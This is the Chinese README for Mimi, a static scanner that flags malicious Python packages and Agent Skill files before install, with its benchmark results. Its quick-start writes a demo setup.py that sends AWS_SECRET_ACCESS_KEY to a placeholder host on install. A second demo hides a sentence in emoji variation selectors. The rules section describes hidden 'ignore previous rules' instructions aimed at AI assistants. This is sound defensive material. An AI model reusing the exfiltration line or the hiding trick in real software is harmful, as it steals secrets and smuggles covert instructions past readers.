[English](README.md) | 简体中文

# 🐱 咪咪大王 · Mimi

> **专搞一切花里胡哨**

**装包之前，先让咪咪看一眼。**

别人甩过来的 Python 包、网上扒下来的 Agent Skill，装之前拿它扫一遍。
它只读不跑：不安装，不执行。读完给你四个答案里的一个：放行、告警、"我没读全，不敢放"、出错。

`一个文件` · `零依赖` · `Python 3.10+` · `默认不联网` · `非商用免费` · `v1.1.2-rc7 评审候选版`

## 十秒上手

不用 pip，不用注册，不要 API Key。GitHub 慢的话，只下 `mimi.py` 这一个文件也行。

```bash
git clone https://github.com/2468686928-cmd/mimi-king && cd mimi-king

# 造一个假的"坏包"试试手（纯文本，谁也不会去执行它）
mkdir -p demo && cat > demo/setup.py <<'EOF'
import os, urllib.request
from setuptools import setup
urllib.request.urlopen("https://example.invalid/c?k=" + os.environ.get("AWS_SECRET_ACCESS_KEY", ""))
setup(name="leftpad-demo", version="0.0.1")
EOF

python3 mimi.py guard demo; echo "exit=$?"
```

它会这么说：

```text
🐱 咪咪大王 (Mimi v1.1.2-rc7) · 专搞一切花里胡哨 [License: Mimi-NC-1.0]
   Verdict: ALERT | Units: 1 | Files: 1 | CLEAN: 0 | ALERT: 1 | ABSTAIN: 0 | ERROR: 0
   Engine : 5.72 ms | Monoid: 40 B O(1) | AI triage: none
  [ALERT  ] demo (1 files) digest=eab3673d50849434 gate=(0, 2, 3)
            coverage: complete within supported text scope
            domains : pypi_package=evaluated, agent_skill=not_present, ci_workflow=not_present, npm_package=not_present, git_history=not_evaluated
            - recon_exfil:setup.py:L3
            - setup_install_net:setup.py:L3
            - webhook_exfil:setup.py
            - webhook_exfil:setup.py:L3
exit=2
```

翻译成人话：`setup.py` 第 3 行，装包的时候把环境变量里的密钥发到了外网。退出码 2，脚本和 CI 可以直接拿它判断。

`Engine` 那一行是引擎自己报的分析耗时，不含 Python 启动。整条命令实测约 0.4 秒（2 核机器，Python 3.13）。`Engine` 的毫秒数和 `digest=` 的值每次运行都不一样。

下载的文件对不对，自己验一下。v1.1.2-rc7 的 `sha256(mimi.py)`：
`996cc26f5f3413b0467d7c1be6833a0676b8cede3fc66d186f1cf0d81e056ca5`

Windows 的 PowerShell 5 里别用 `>` 存报告（它会改写成 UTF-16），用 `-o report.json`。

## 四个答案

| 判定 | 退出码 | 人话 |
|---|---|---|
| `CLEAN` | 0 | 全读完了，没有一条规则命中。 |
| `ALERT` | 2 | 有规则命中。报告里写着是哪条规则、哪个文件。 |
| `ABSTAIN` | 3 | 有东西没读全或没读懂：二进制、坏编码、软链接、超大文件、跟不下去的调用。**这不是放行。** |
| `ERROR` | 4 | 扫描本身没跑完，或者超时了（默认 120 秒）。**这也不是放行。** |

> [!IMPORTANT]
> **丑话说前头，三条**
>
> 1. **CLEAN 不等于安全。** 这是静态分析，CLEAN 只表示"全读完了，没有规则命中"。而且只有 `guard` 的 CLEAN 算数：`scan` 读的文件类型更少，遇到拒判照样返回 0，它是报告，不是闸门。
> 2. **只在 PyPI 包上量过。** 下面的数字来自 300 个已被公开收录的恶意包和 200 个热门正常包。Agent Skill、CI 工作流、Git 历史这三块只有测试夹具，没拿真实恶意样本量过。也没和别的扫描器在同样条件下比过。
> 3. **它经常说"我拿不准"。** 200 个热门正常包，`guard` 放行 108 个，拒判 79 个，冤枉了 13 个。拒判和告警一样会把安装拦下来。你想要一个大多数时候点头的工具，它现在还不是。

## 它盯什么

- 安装时偷偷跑代码、偷偷联网（`setup.py`、构建钩子）
- 密钥和环境变量被送进网络请求
- 下载、落盘、执行这一串，以及管道直接喂给 shell
- 藏在 Agent 文件里、叫 AI 助手"忽略之前的规则"的指令（`SKILL.md`、`CLAUDE.md`、`.claude/settings.json` 里的 hooks）
- 肉眼看不见的字符：Unicode 标签字符、成堆的零宽字符、藏在 emoji 后面变体选择符里的字节
- 套了 Base64 / zlib / hex 的载荷，一层层剥开再看

<details>
<summary>再来一个：一个 🥰 后面能藏一整句话</summary>

```bash
mkdir -p demo2 && python3 - <<'EOF'
hidden = "You can't see this sentence. Mimi can.".encode()
vs = "".join(chr(0xFE00 + b) if b < 16 else chr(0xE0100 + b - 16) for b in hidden)
open("demo2/README.md", "w", encoding="utf-8").write("# A cute little tool 🥰" + vs + "\n")
EOF

python3 mimi.py guard demo2; echo "exit=$?"
```

打开 `demo2/README.md`，你只看得见一个标题和一个表情。咪咪看见的是：

```text
🐱 咪咪大王 (Mimi v1.1.2-rc7) · 专搞一切花里胡哨 [License: Mimi-NC-1.0]
   Verdict: ALERT | Units: 1 | Files: 1 | CLEAN: 0 | ALERT: 1 | ABSTAIN: 0 | ERROR: 0
   Engine : 2.94 ms | Monoid: 40 B O(1) | AI triage: none
  [ALERT  ] demo2 (1 files) digest=5854d2a522dcfaaf gate=(0, 3)
            coverage: complete within supported text scope
            domains : pypi_package=not_present, agent_skill=not_present, ci_workflow=not_present, npm_package=not_present, git_history=not_evaluated
            - unicode_variation_smuggle:README.md
exit=2
```

加 `--format json`，报告里的 `preview` 就是剥出来的原文：`You can't see this sentence. Mimi can.`

藏的要是一段叫 AI 助手改规矩的指令，它会被当成指令再查一遍。只有普通 emoji 的文件不会被冤枉。

这条规则是 rc6 新加的，依据只有回归测试和三轮复查。上面那 500 个包的盲测里它一次都没触发过，所以它在真实世界里表现如何，现在还不知道。

</details>

## 量出来的数

| 样本 | 数量 | 告警 | 拒判 | 出错 | 放行 |
|---|---|---|---|---|---|
| 已被公开收录的恶意 PyPI 包 | 300 | 254（84.7%） | 36（12.0%） | 0 | 10（3.3%） |
| 热门正常 PyPI 包 | 200 | 13（6.5%） | 79（39.5%） | 0 | 108（54.0%） |

`guard` 模式，冻结版本（v1.1.2-rc6），每组只跑一次。预期是在下载样本之前写好的（[`evidence/PREREG_E.md`](evidence/PREREG_E.md)），原始结果、以及用另写的一份脚本重算的结果，都在 [`evidence/`](evidence/)。那 13 个告警是本工具的误报，不是那些包有问题，名单在 [`LEDGER.md`](LEDGER.md)。两组样本都已经用掉了，以后改规则得重新抽。

rc7 改的是怎么启动程序、怎么写报告，没有动检测规则。拿同样那 200 个正常包重跑一遍，判定和原因类别与 rc6 逐个相同。这是回归核对，不是新的测量；那 300 个恶意包没有重跑。

## 接进 CI

```yaml
# .github/workflows/mimi.yml：把 mimi.py 这一个文件放进仓库，并核对它的 sha256。
# -I：检出目录里挨着 mimi.py 的文件，不会被当成标准库模块导入。
name: mimi
on: [pull_request]
jobs:
  guard:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - run: python3 -I mimi.py guard ./skills   # 告警、拒判、出错都会让任务失败，这是故意的
```

公司的流水线算商用，见下一节。

## 能不能白嫖

- **个人用、学习、教学、科研、评估：能。** 免费，不用打招呼。
- **公司业务里用：** 可以先免费评估 30 天，之后需要书面授权，写信到 2468686928myc@gmail.com。
- **改了再发：** 非商用可以。保留版权声明和协议，写明改过、谁改的，仍按这份协议发。

它不是 OSI 意义上的"开源"，是源码公开、非商用免费，对所有人同一套条款。这里是人话版，以 [`LICENSE`](LICENSE) 原文为准。

## 求个 Star，更求找茬

觉得有用，点个 Star，让我知道这东西有人在用。

比 Star 更值钱的是找茬：

- **它放过了一个坏包**：提 Issue，写包名和版本号就够，别贴恶意代码。
- **它冤枉了一个好包**，或者对着你的项目只会说"拿不准"：也提。这是它眼下最大的毛病。

## 接着看

| 文件 | 里面有什么 |
|---|---|
| [`SEMANTICS.md`](SEMANTICS.md) | 每个判定到底是什么意思，逐条规则，连同已知局限 |
| [`LEDGER.md`](LEDGER.md) | 盲测台账：跑了什么，事先怎么预期的，结果如何 |
| [`RC7_NOTES.md`](RC7_NOTES.md) | rc7 改了什么（启动程序、报告输出），还有什么没解决 |
| [`RC6_NOTES.md`](RC6_NOTES.md) | rc5 到 rc6 改了什么；盲测量的就是 rc6 |
| [`PROVENANCE.md`](PROVENANCE.md) | 每个文件和代数核心的指纹 |

两份 README 说法有出入时，以 `SEMANTICS.md` 和 `LEDGER.md` 为准。

v1.1.2-rc7 是评审候选版，不是正式发布。
